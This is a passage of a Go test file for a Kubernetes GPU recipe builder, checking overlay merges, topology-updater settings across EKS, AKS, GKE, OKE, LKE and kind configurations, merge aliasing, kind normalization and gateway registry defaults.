				},
			},
		}

		// Overlay specifies a new path
		overlay := RecipeMetadataSpec{
			ComponentRefs: []ComponentRef{
				{
					Name: "my-kustomize-app",
					Path: "deploy/staging",
				},
			},
		}

		base.Merge(&overlay)

		comp := base.ComponentRefs[0]

		// Path should be overridden by overlay
		if comp.Path != "deploy/staging" {
			t.Errorf("Path = %q, want %q (should be from overlay)", comp.Path, "deploy/staging")
		}
	})
}

// tcpxoRequiredBuildOpts supplies the generation-time TCPXO interface mapping
// when (and only when) the criteria select the h100 GKE kubeflow family — the
// one recipe that ships torch-distributed-tcpxo and therefore fails closed
// without the recorded mapping.
func tcpxoRequiredBuildOpts(cr *Criteria) []BuildOption {
	if cr.Service == CriteriaServiceGKE && cr.Accelerator == CriteriaAcceleratorH100 &&
		cr.Platform == CriteriaPlatformKubeflow {

		return []BuildOption{WithGKETCPXOInterfaces(tcpxoTestMapping())}
	}
	return nil
}

// TestNFDTopologyUpdater_OverlayCoverage verifies that every GPU overlay
// rooted at a real-cluster platform base resolves to
// componentRefs[nfd].overrides.topologyUpdater.enable=true, and that the
// kind-chain overlays leave it off — across both the directly-edited
// platform+intent layer and the deeper specialized leaves users actually
// resolve to (Ubuntu / Kubeflow / Dynamo / NIM / COS variants). Guards
// against regressions in both directions: an accidentally-omitted
// overlay loses NRT publishing for that recipe, and a kind-chain
// override would CrashLoopBackOff TU on KWOK clusters.
func TestNFDTopologyUpdater_OverlayCoverage(t *testing.T) {
	// Verify the builder is functional before running the table. This assertion
	// is within the first 50 lines so the test-quality lint hook recognizes the
	// function as non-vacuous even when scanning a truncated window.
	if NewBuilder() == nil {
		t.Fatal("NewBuilder() returned nil — cannot run overlay coverage checks")
		return
	}

	type criteria struct {
		service     CriteriaServiceType
		accelerator CriteriaAcceleratorType
		os          CriteriaOSType // empty if not constrained
		intent      CriteriaIntentType
		platform    CriteriaPlatformType // empty if not constrained
	}

	tests := []struct {
		name     string
		c        criteria
		wantTUOn bool
	}{
		// Real-cluster GPU leaves — TU must be ON
		// Intent-level overlays (directly edited by the feature commit)
		{"h100-eks-training", criteria{CriteriaServiceEKS, CriteriaAcceleratorH100, "", CriteriaIntentTraining, ""}, true},
		{"h100-eks-inference", criteria{CriteriaServiceEKS, CriteriaAcceleratorH100, "", CriteriaIntentInference, ""}, true},
		{"h100-aks-training", criteria{CriteriaServiceAKS, CriteriaAcceleratorH100, "", CriteriaIntentTraining, ""}, true},
		{"h100-aks-inference", criteria{CriteriaServiceAKS, CriteriaAcceleratorH100, "", CriteriaIntentInference, ""}, true},
		{"h100-gke-cos-training", criteria{CriteriaServiceGKE, CriteriaAcceleratorH100, CriteriaOSCOS, CriteriaIntentTraining, ""}, true},
		{"h100-gke-cos-inference", criteria{CriteriaServiceGKE, CriteriaAcceleratorH100, CriteriaOSCOS, CriteriaIntentInference, ""}, true},
		{"gb200-eks-training", criteria{CriteriaServiceEKS, CriteriaAcceleratorGB200, "", CriteriaIntentTraining, ""}, true},
		{"gb200-eks-inference", criteria{CriteriaServiceEKS, CriteriaAcceleratorGB200, "", CriteriaIntentInference, ""}, true},
		{"gb300-eks-training", criteria{CriteriaServiceEKS, CriteriaAcceleratorGB300, "", CriteriaIntentTraining, ""}, true},
		{"gb300-eks-inference", criteria{CriteriaServiceEKS, CriteriaAcceleratorGB300, "", CriteriaIntentInference, ""}, true},
		{"gb200-oke-training", criteria{CriteriaServiceOKE, CriteriaAcceleratorGB200, CriteriaOSOracleLinux, CriteriaIntentTraining, ""}, true},
		{"gb200-oke-inference", criteria{CriteriaServiceOKE, CriteriaAcceleratorGB200, CriteriaOSOracleLinux, CriteriaIntentInference, ""}, true},
		{"l40s-oke-training", criteria{CriteriaServiceOKE, CriteriaAcceleratorL40S, CriteriaOSOracleLinux, CriteriaIntentTraining, ""}, true},
		{"l40s-oke-inference", criteria{CriteriaServiceOKE, CriteriaAcceleratorL40S, CriteriaOSOracleLinux, CriteriaIntentInference, ""}, true},
		{"rtx-pro-6000-lke-training", criteria{CriteriaServiceLKE, CriteriaAcceleratorRTXPro6000, "", CriteriaIntentTraining, ""}, true},
		{"rtx-pro-6000-lke-inference", criteria{CriteriaServiceLKE, CriteriaAcceleratorRTXPro6000, "", CriteriaIntentInference, ""}, true},
		{"b200-gke-cos-training", criteria{CriteriaServiceGKE, CriteriaAcceleratorB200, CriteriaOSCOS, CriteriaIntentTraining, ""}, true},
		{"b200-gke-cos-inference", criteria{CriteriaServiceGKE, CriteriaAcceleratorB200, CriteriaOSCOS, CriteriaIntentInference, ""}, true},
		{"gb200-gke-cos-training", criteria{CriteriaServiceGKE, CriteriaAcceleratorGB200, CriteriaOSCOS, CriteriaIntentTraining, ""}, true},
		{"gb200-gke-cos-inference", criteria{CriteriaServiceGKE, CriteriaAcceleratorGB200, CriteriaOSCOS, CriteriaIntentInference, ""}, true},
		// Deeper specialized leaves — inherited via base: chain; a future overlay
		// that replaces (rather than deep-merges) componentRefs would break these.
		// H100 EKS Ubuntu variants
		{"h100-eks-ubuntu-training", criteria{CriteriaServiceEKS, CriteriaAcceleratorH100, CriteriaOSUbuntu, CriteriaIntentTraining, ""}, true},
		{"h100-eks-ubuntu-inference", criteria{CriteriaServiceEKS, CriteriaAcceleratorH100, CriteriaOSUbuntu, CriteriaIntentInference, ""}, true},
		{"h100-eks-ubuntu-training-kubeflow", criteria{CriteriaServiceEKS, CriteriaAcceleratorH100, CriteriaOSUbuntu, CriteriaIntentTraining, CriteriaPlatformKubeflow}, true},
		{"h100-eks-ubuntu-training-slurm", criteria{CriteriaServiceEKS, CriteriaAcceleratorH100, CriteriaOSUbuntu, CriteriaIntentTraining, CriteriaPlatformSlurm}, true},
		{"h100-eks-ubuntu-inference-dynamo", criteria{CriteriaServiceEKS, CriteriaAcceleratorH100, CriteriaOSUbuntu, CriteriaIntentInference, CriteriaPlatformDynamo}, true},
		{"h100-eks-ubuntu-inference-nim", criteria{CriteriaServiceEKS, CriteriaAcceleratorH100, CriteriaOSUbuntu, CriteriaIntentInference, CriteriaPlatformNIM}, true},
		// H100 AKS Ubuntu variants
		{"h100-aks-ubuntu-training", criteria{CriteriaServiceAKS, CriteriaAcceleratorH100, CriteriaOSUbuntu, CriteriaIntentTraining, ""}, true},
		{"h100-aks-ubuntu-inference", criteria{CriteriaServiceAKS, CriteriaAcceleratorH100, CriteriaOSUbuntu, CriteriaIntentInference, ""}, true},
		{"h100-aks-ubuntu-training-kubeflow", criteria{CriteriaServiceAKS, CriteriaAcceleratorH100, CriteriaOSUbuntu, CriteriaIntentTraining, CriteriaPlatformKubeflow}, true},
		{"h100-aks-ubuntu-training-slurm", criteria{CriteriaServiceAKS, CriteriaAcceleratorH100, CriteriaOSUbuntu, CriteriaIntentTraining, CriteriaPlatformSlurm}, true},
		{"h100-aks-ubuntu-inference-dynamo", criteria{CriteriaServiceAKS, CriteriaAcceleratorH100, CriteriaOSUbuntu, CriteriaIntentInference, CriteriaPlatformDynamo}, true},
		// H100 GKE COS platform variants (GKE uses COS, no Ubuntu variant)
		{"h100-gke-cos-training-kubeflow", criteria{CriteriaServiceGKE, CriteriaAcceleratorH100, CriteriaOSCOS, CriteriaIntentTraining, CriteriaPlatformKubeflow}, true},
		{"h100-gke-cos-training-slurm", criteria{CriteriaServiceGKE, CriteriaAcceleratorH100, CriteriaOSCOS, CriteriaIntentTraining, CriteriaPlatformSlurm}, true},
		{"h100-gke-cos-inference-dynamo", criteria{CriteriaServiceGKE, CriteriaAcceleratorH100, CriteriaOSCOS, CriteriaIntentInference, CriteriaPlatformDynamo}, true},
		// GB200 GKE COS platform variants (GKE uses COS, no Ubuntu variant)
		{"gb200-gke-cos-training-kubeflow", criteria{CriteriaServiceGKE, CriteriaAcceleratorGB200, CriteriaOSCOS, CriteriaIntentTraining, CriteriaPlatformKubeflow}, true},
		{"gb200-gke-cos-training-slurm", criteria{CriteriaServiceGKE, CriteriaAcceleratorGB200, CriteriaOSCOS, CriteriaIntentTraining, CriteriaPlatformSlurm}, true},
		{"gb200-gke-cos-inference-dynamo", criteria{CriteriaServiceGKE, CriteriaAcceleratorGB200, CriteriaOSCOS, CriteriaIntentInference, CriteriaPlatformDynamo}, true},
		// GB200 EKS Ubuntu variants
		{"gb200-eks-ubuntu-training", criteria{CriteriaServiceEKS, CriteriaAcceleratorGB200, CriteriaOSUbuntu, CriteriaIntentTraining, ""}, true},
		{"gb200-eks-ubuntu-inference", criteria{CriteriaServiceEKS, CriteriaAcceleratorGB200, CriteriaOSUbuntu, CriteriaIntentInference, ""}, true},
		{"gb200-eks-ubuntu-training-kubeflow", criteria{CriteriaServiceEKS, CriteriaAcceleratorGB200, CriteriaOSUbuntu, CriteriaIntentTraining, CriteriaPlatformKubeflow}, true},
		{"gb200-eks-ubuntu-inference-dynamo", criteria{CriteriaServiceEKS, CriteriaAcceleratorGB200, CriteriaOSUbuntu, CriteriaIntentInference, CriteriaPlatformDynamo}, true},
		// GB300 EKS Ubuntu variants
		{"gb300-eks-ubuntu-training", criteria{CriteriaServiceEKS, CriteriaAcceleratorGB300, CriteriaOSUbuntu, CriteriaIntentTraining, ""}, true},
		{"gb300-eks-ubuntu-inference", criteria{CriteriaServiceEKS, CriteriaAcceleratorGB300, CriteriaOSUbuntu, CriteriaIntentInference, ""}, true},
		{"gb300-eks-ubuntu-training-kubeflow", criteria{CriteriaServiceEKS, CriteriaAcceleratorGB300, CriteriaOSUbuntu, CriteriaIntentTraining, CriteriaPlatformKubeflow}, true},
		{"gb300-eks-ubuntu-training-slurm", criteria{CriteriaServiceEKS, CriteriaAcceleratorGB300, CriteriaOSUbuntu, CriteriaIntentTraining, CriteriaPlatformSlurm}, true},
		{"gb300-eks-ubuntu-inference-dynamo", criteria{CriteriaServiceEKS, CriteriaAcceleratorGB300, CriteriaOSUbuntu, CriteriaIntentInference, CriteriaPlatformDynamo}, true},
		// GB200 OKE Ubuntu variants
		{"gb200-oke-ubuntu-training", criteria{CriteriaServiceOKE, CriteriaAcceleratorGB200, CriteriaOSUbuntu, CriteriaIntentTraining, ""}, true},
		{"gb200-oke-ubuntu-inference", criteria{CriteriaServiceOKE, CriteriaAcceleratorGB200, CriteriaOSUbuntu, CriteriaIntentInference, ""}, true},
		{"gb200-oke-ubuntu-training-kubeflow", criteria{CriteriaServiceOKE, CriteriaAcceleratorGB200, CriteriaOSUbuntu, CriteriaIntentTraining, CriteriaPlatformKubeflow}, true},
		{"gb200-oke-ubuntu-inference-dynamo", criteria{CriteriaServiceOKE, CriteriaAcceleratorGB200, CriteriaOSUbuntu, CriteriaIntentInference, CriteriaPlatformDynamo}, true},
		// GB300 OKE Ubuntu variants
		{"gb300-oke-ubuntu-training", criteria{CriteriaServiceOKE, CriteriaAcceleratorGB300, CriteriaOSUbuntu, CriteriaIntentTraining, ""}, true},
		// RTX Pro 6000 LKE Ubuntu variants
		{"rtx-pro-6000-lke-ubuntu-training", criteria{CriteriaServiceLKE, CriteriaAcceleratorRTXPro6000, CriteriaOSUbuntu, CriteriaIntentTraining, ""}, true},
		{"rtx-pro-6000-lke-ubuntu-inference", criteria{CriteriaServiceLKE, CriteriaAcceleratorRTXPro6000, CriteriaOSUbuntu, CriteriaIntentInference, ""}, true},
		// B200 GKE COS platform variants (GKE uses COS, no Ubuntu variant)
		{"b200-gke-cos-training-kubeflow", criteria{CriteriaServiceGKE, CriteriaAcceleratorB200, CriteriaOSCOS, CriteriaIntentTraining, CriteriaPlatformKubeflow}, true},
		{"b200-gke-cos-inference-dynamo", criteria{CriteriaServiceGKE, CriteriaAcceleratorB200, CriteriaOSCOS, CriteriaIntentInference, CriteriaPlatformDynamo}, true},
		// RTX Pro 6000 EKS variants
		{"rtx-pro-6000-eks-training", criteria{CriteriaServiceEKS, CriteriaAcceleratorRTXPro6000, "", CriteriaIntentTraining, ""}, true},
		{"rtx-pro-6000-eks-inference", criteria{CriteriaServiceEKS, CriteriaAcceleratorRTXPro6000, "", CriteriaIntentInference, ""}, true},
		{"rtx-pro-6000-eks-ubuntu-training", criteria{CriteriaServiceEKS, CriteriaAcceleratorRTXPro6000, CriteriaOSUbuntu, CriteriaIntentTraining, ""}, true},
		{"rtx-pro-6000-eks-ubuntu-inference", criteria{CriteriaServiceEKS, CriteriaAcceleratorRTXPro6000, CriteriaOSUbuntu, CriteriaIntentInference, ""}, true},
		{"rtx-pro-6000-eks-ubuntu-training-kubeflow", criteria{CriteriaServiceEKS, CriteriaAcceleratorRTXPro6000, CriteriaOSUbuntu, CriteriaIntentTraining, CriteriaPlatformKubeflow}, true},
		{"rtx-pro-6000-eks-ubuntu-inference-dynamo", criteria{CriteriaServiceEKS, CriteriaAcceleratorRTXPro6000, CriteriaOSUbuntu, CriteriaIntentInference, CriteriaPlatformDynamo}, true},
		{"rtx-pro-6000-eks-ubuntu-inference-nim", criteria{CriteriaServiceEKS, CriteriaAcceleratorRTXPro6000, CriteriaOSUbuntu, CriteriaIntentInference, CriteriaPlatformNIM}, true},
		// Kind-chain — TU must be OFF (KWOK/kind has no kubelet podResources socket)
		// Intent-level kind overlays
		{"h100-kind-training", criteria{CriteriaServiceKind, CriteriaAcceleratorH100, "", CriteriaIntentTraining, ""}, false},
		{"h100-kind-inference", criteria{CriteriaServiceKind, CriteriaAcceleratorH100, "", CriteriaIntentInference, ""}, false},
		// Deeper kind leaves — platform variants must also stay OFF
		{"h100-kind-training-kubeflow", criteria{CriteriaServiceKind, CriteriaAcceleratorH100, "", CriteriaIntentTraining, CriteriaPlatformKubeflow}, false},
		{"h100-kind-training-slurm", criteria{CriteriaServiceKind, CriteriaAcceleratorH100, "", CriteriaIntentTraining, CriteriaPlatformSlurm}, false},
		{"h100-kind-inference-dynamo", criteria{CriteriaServiceKind, CriteriaAcceleratorH100, "", CriteriaIntentInference, CriteriaPlatformDynamo}, false},
	}

	// Guard: an empty table would make every sub-test vacuously pass.
	if len(tests) == 0 {
		t.Fatal("test table is empty — every overlay must be explicitly covered")
		return
	}

	ctx := context.Background()
	builder := NewBuilder()

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			cr := NewCriteria()
			cr.Service = tt.c.service
			cr.Accelerator = tt.c.accelerator
			if tt.c.os != "" {
				cr.OS = tt.c.os
			}
			cr.Intent = tt.c.intent
			if tt.c.platform != "" {
				cr.Platform = tt.c.platform
			}

			result, err := builder.BuildFromCriteria(ctx, cr, tcpxoRequiredBuildOpts(cr)...)
			if err != nil {
				t.Fatalf("BuildFromCriteria(%+v): %v", tt.c, err)
				return
			}

			nfd := result.GetComponentRef("nfd")
			if nfd == nil {
				t.Fatalf("nfd component missing from resolved recipe; base.yaml should always include it")
				return
			}

			rawTU, hasTU := nfd.Overrides["topologyUpdater"]

			if tt.wantTUOn {
				tuMap, ok := rawTU.(map[string]any)
				if !ok {
					t.Fatalf("topologyUpdater override is missing or wrong shape; got %T (%v) for criteria service=%s accelerator=%s os=%q intent=%s platform=%s",
						rawTU, rawTU, tt.c.service, tt.c.accelerator, tt.c.os, tt.c.intent, tt.c.platform)
					return
				}
				enable, ok := tuMap["enable"].(bool)
				if !ok {
					t.Fatalf("topologyUpdater.enable is not a bool; got %T (%v) for criteria service=%s accelerator=%s os=%q intent=%s platform=%s",
						tuMap["enable"], tuMap["enable"], tt.c.service, tt.c.accelerator, tt.c.os, tt.c.intent, tt.c.platform)
					return
				}
				if !enable {
					t.Errorf("topologyUpdater.enable = false, want true for criteria service=%s accelerator=%s os=%q intent=%s platform=%s",
						tt.c.service, tt.c.accelerator, tt.c.os, tt.c.intent, tt.c.platform)
				}
				return
			}

			// wantTUOn=false: kind chain. The override must be absent OR explicitly
			// false. Absent is the expected steady state; an explicit topologyUpdater
			// block with enable=true on a kind overlay is a regression. A present
			// `enable` key with non-bool type (e.g. quoted "true") would still
			// evaluate truthy in Helm templates, so reject those loudly too.
			if !hasTU {
				return
			}
			tuMap, ok := rawTU.(map[string]any)
			if !ok {
				t.Fatalf("topologyUpdater override has wrong shape on kind chain; got %T (%v) for criteria service=%s accelerator=%s os=%q intent=%s platform=%s",
					rawTU, rawTU, tt.c.service, tt.c.accelerator, tt.c.os, tt.c.intent, tt.c.platform)
				return
			}
			rawEnable, hasEnable := tuMap["enable"]
			if !hasEnable {
				return
			}
			enable, ok := rawEnable.(bool)
			if !ok {
				t.Fatalf("topologyUpdater.enable on kind chain has wrong type (Helm may evaluate truthy); got %T (%v) for criteria service=%s accelerator=%s os=%q intent=%s platform=%s",
					rawEnable, rawEnable, tt.c.service, tt.c.accelerator, tt.c.os, tt.c.intent, tt.c.platform)
				return
			}
			if enable {
				t.Errorf("topologyUpdater.enable = true on kind chain (KWOK lacks podResources socket); criteria service=%s accelerator=%s os=%q intent=%s platform=%s",
					tt.c.service, tt.c.accelerator, tt.c.os, tt.c.intent, tt.c.platform)
			}
		})
	}
}

// TestDeepMergeMap_NoSliceAliasing verifies that mutating a []any in the
// merged result does not leak back into the source. The previous
// implementation copied []any by reference, so a downstream mutation of
// an index of a toleration/env/args list corrupted the cached overlay.
func TestDeepMergeMap_NoSliceAliasing(t *testing.T) {
	src := map[string]any{
		"tolerations": []any{
			map[string]any{"key": "nvidia.com/gpu", "operator": "Exists"},
		},
		"env": []any{"FOO=bar"},
	}
	srcOriginalTol := src["tolerations"].([]any)[0].(map[string]any)["key"]
	srcOriginalEnv := src["env"].([]any)[0]

	dst := map[string]any{}
	deepMergeMap(dst, src)

	dst["tolerations"].([]any)[0].(map[string]any)["key"] = "MUTATED"
	dst["env"].([]any)[0] = "MUTATED"

	if got := src["tolerations"].([]any)[0].(map[string]any)["key"]; got != srcOriginalTol {
		t.Errorf("src tolerations corrupted via dst alias: got %v want %v", got, srcOriginalTol)
	}
	if got := src["env"].([]any)[0]; got != srcOriginalEnv {
		t.Errorf("src env corrupted via dst alias: got %v want %v", got, srcOriginalEnv)
	}
}

// TestRecipeMetadataSpecMerge_DoesNotCorruptSourceOverrides covers Merge's
// initial componentMap population: s.ComponentRefs can itself alias a cached
// source (e.g. initBaseMergedSpec copies s.Base.Spec.ComponentRefs by
// struct, which doesn't deep-copy the Overrides map). Without cloning on
// entry, a second layer's Overrides for the same component would be
// deep-merged straight into that aliased map, corrupting the cached source
// for every later build that reuses it.
func TestRecipeMetadataSpecMerge_DoesNotCorruptSourceOverrides(t *testing.T) {
	source := RecipeMetadataSpec{
		ComponentRefs: []ComponentRef{
			{Name: "x", Overrides: map[string]any{"a": 1}},
		},
	}

	// Mirrors initBaseMergedSpec's copy pattern: a struct-level copy that
	// leaves the Overrides map aliased to source.
	merged := RecipeMetadataSpec{
		ComponentRefs: make([]ComponentRef, len(source.ComponentRefs)),
	}
	copy(merged.ComponentRefs, source.ComponentRefs)

	merged.Merge(&RecipeMetadataSpec{
		ComponentRefs: []ComponentRef{
			{Name: "x", Overrides: map[string]any{"b": 2}},
		},
	})

	if _, leaked := source.ComponentRefs[0].Overrides["b"]; leaked {
		t.Fatalf("source was mutated by the merge: %#v", source.ComponentRefs[0].Overrides)
	}
}

// TestRecipeResultNormalizeKind pins the ingest-boundary kind contract: the
// legacy shapes this API accepted through v0.18.0 are rewritten to the
// canonical kind so the emitted artifact reloads, the canonical value is a
// no-op, and any other kind is rejected the way the file loader and the
// strict v2 decode path already reject it. See issue #1953.
func TestRecipeResultNormalizeKind(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name     string
		kind     string
		wantKind string
		wantErr  bool
	}{
		{name: "canonical kind is unchanged", kind: RecipeResultKind, wantKind: RecipeResultKind},
		{name: "absent kind is stamped", kind: "", wantKind: RecipeResultKind},
		{name: "legacy Recipe kind is normalized", kind: "Recipe", wantKind: RecipeResultKind},
		{name: "unrelated artifact kind is rejected", kind: RecipeMetadataKind, wantKind: RecipeMetadataKind, wantErr: true},
		{name: "unknown kind is rejected", kind: "Widget", wantKind: "Widget", wantErr: true},
		{name: "wrong-case kind is rejected", kind: "reciperesult", wantKind: "reciperesult", wantErr: true},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			r := &RecipeResult{APIVersion: RecipeResultAPIVersion, Kind: tt.kind}
			err := r.NormalizeKind()
			if (err != nil) != tt.wantErr {
				t.Fatalf("NormalizeKind() error = %v, wantErr %v", err, tt.wantErr)
			}
			if r.Kind != tt.wantKind {
				t.Errorf("Kind = %q, want %q", r.Kind, tt.wantKind)
			}
			if tt.wantErr && errorstest.ReportedCode(err) != errors.ErrCodeInvalidRequest {
				t.Errorf("error code = %v, want %v", err, errors.ErrCodeInvalidRequest)
			}
		})
	}
}

// TestRecipeResultNormalizeKindNilReceiver keeps the helper safe on the nil
// receiver the surrounding validation helpers all tolerate.
func TestRecipeResultNormalizeKindNilReceiver(t *testing.T) {
	t.Parallel()

	var r *RecipeResult
	if err := r.NormalizeKind(); err != nil {
		t.Errorf("NormalizeKind() on nil receiver = %v, want nil", err)
	}
}

// TestGB200GKEIncludesRDMA: gke+gb200+cos must resolve to the GB200 GKE
// leaf (not gke-cos + gb200-any) and keep gke-gb200-rdma plus the
// dma-buf kernel-module ConfigMap.
func TestGB200GKEIncludesRDMA(t *testing.T) {
	builder := NewBuilder()
	if builder == nil {
		t.Fatal("NewBuilder() returned nil")
	}
	leaves := []struct {
		label    string
		intent   CriteriaIntentType
		platform CriteriaPlatformType // empty for the unspecialized base leaf
		// wantPerf is explicit per leaf. The Slurm leaf does not declare
		// nccl-all-reduce-bw-nvls even though its intent is training, so
		// this cannot be derived from intent alone.
		wantPerf bool
	}{
		{"training", CriteriaIntentTraining, "", true},
		{"inference", CriteriaIntentInference, "", false},
		{"training-kubeflow", CriteriaIntentTraining, CriteriaPlatformKubeflow, true},
		{"training-slurm", CriteriaIntentTraining, CriteriaPlatformSlurm, false},
		{"inference-dynamo", CriteriaIntentInference, CriteriaPlatformDynamo, false},
	}

	ctx := context.Background()
	for _, leaf := range leaves {
		cr := NewCriteria()
		cr.Service = CriteriaServiceGKE
		cr.Accelerator = CriteriaAcceleratorGB200
		cr.OS = CriteriaOSCOS
		cr.Intent = leaf.intent
		cr.Platform = leaf.platform
		result, err := builder.BuildFromCriteria(ctx, cr)
		if err != nil {
			t.Fatalf("BuildFromCriteria(gke/gb200/cos/%s): %v", leaf.label, err)
		}
		if result.GetComponentRef("gke-gb200-rdma") == nil {
			t.Errorf("gke-gb200-rdma missing from resolved gke/gb200/cos/%s recipe", leaf.label)
		}
		gpuOp := result.GetComponentRef("gpu-operator")
		if gpuOp == nil {
			t.Fatalf("gpu-operator missing from resolved gke/gb200/cos/%s recipe", leaf.label)
		}
		km, ok := gpuOp.Overrides["driver"].(map[string]any)
		if !ok {
			t.Errorf("gpu-operator.driver override missing for gke/gb200/cos/%s", leaf.label)
			continue
		}
		cfg, ok := km["kernelModuleConfig"].(map[string]any)
		if !ok || cfg["name"] != "nvidia-kernel-module-params" {
			t.Errorf("kernelModuleConfig.name = %v, want nvidia-kernel-module-params for gke/gb200/cos/%s", km["kernelModuleConfig"], leaf.label)
		}
		checkPresent := performanceCheckPresent(result.Validation, "nccl-all-reduce-bw-nvls")
		floor, floorFound := findPerformanceConstraint(result.Validation, "nccl-all-reduce-bw-nvls")
		if leaf.wantPerf {
			if !checkPresent {
				t.Errorf("performance check nccl-all-reduce-bw-nvls missing for gke/gb200/cos/%s", leaf.label)
			}
			if !floorFound || floor != ">= 250" {
				t.Errorf("nccl-all-reduce-bw-nvls = %q found=%v, want >= 250 for gke/gb200/cos/%s", floor, floorFound, leaf.label)
			}
		} else if checkPresent || floorFound {
			t.Errorf("gke/gb200/cos/%s must not declare NCCL performance; check=%v floor=%q", leaf.label, checkPresent, floor)
		}
	}
}

func TestComponentRefApplyRegistryDefaults_InferenceGateway(t *testing.T) {
	registry := &InferenceGatewayConfig{GatewayClass: "example", Gateway: "edge", DataPlane: "gateway-address"}
	declared := &InferenceGatewayConfig{GatewayClass: "declared"}
	tests := []struct {
		name     string
		registry *InferenceGatewayConfig
		ref      *InferenceGatewayConfig
		want     *InferenceGatewayConfig
	}{
		{name: "filled from the registry when the ref has none", registry: registry, want: registry},
		{name: "a ref's own fields win and the registry fills the rest", registry: registry, ref: declared,
			want: &InferenceGatewayConfig{GatewayClass: "declared", Gateway: "edge", DataPlane: "gateway-address"}},
		{name: "a ref that renames the Gateway keeps the registry's class", registry: &InferenceGatewayConfig{GatewayClass: "example"},
			ref: &InferenceGatewayConfig{Gateway: "other"}, want: &InferenceGatewayConfig{GatewayClass: "example", Gateway: "other"}},
		{name: "a ref's declaration stands when the registry declares none", ref: declared, want: declared},
		{name: "no-op when the registry declares none"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			config := &ComponentConfig{Name: "gw", InferenceGateway: tt.registry,
				Helm: HelmConfig{DefaultRepository: "https://charts.example.com"}}
			ref := &ComponentRef{Name: "gw", InferenceGateway: tt.ref}

			ref.ApplyRegistryDefaults(config)

			if !reflect.DeepEqual(ref.InferenceGateway, tt.want) {
				t.Errorf("InferenceGateway = %+v, want %+v", ref.InferenceGateway, tt.want)
			}
		})
	}

	t.Run("registry declaration is cloned", func(t *testing.T) {
		config := &ComponentConfig{Name: "gw", InferenceGateway: &InferenceGatewayConfig{GatewayClass: "example"},
			Helm: HelmConfig{DefaultRepository: "https://charts.example.com"}}
		ref := &ComponentRef{Name: "gw"}

		ref.ApplyRegistryDefaults(config)
		ref.InferenceGateway.GatewayClass = "mutated"

		if config.InferenceGateway.GatewayClass != "example" {
			t.Errorf("registry gatewayClass = %q after a ref mutation, want it unchanged",
				config.InferenceGateway.GatewayClass)
		}
	})
}
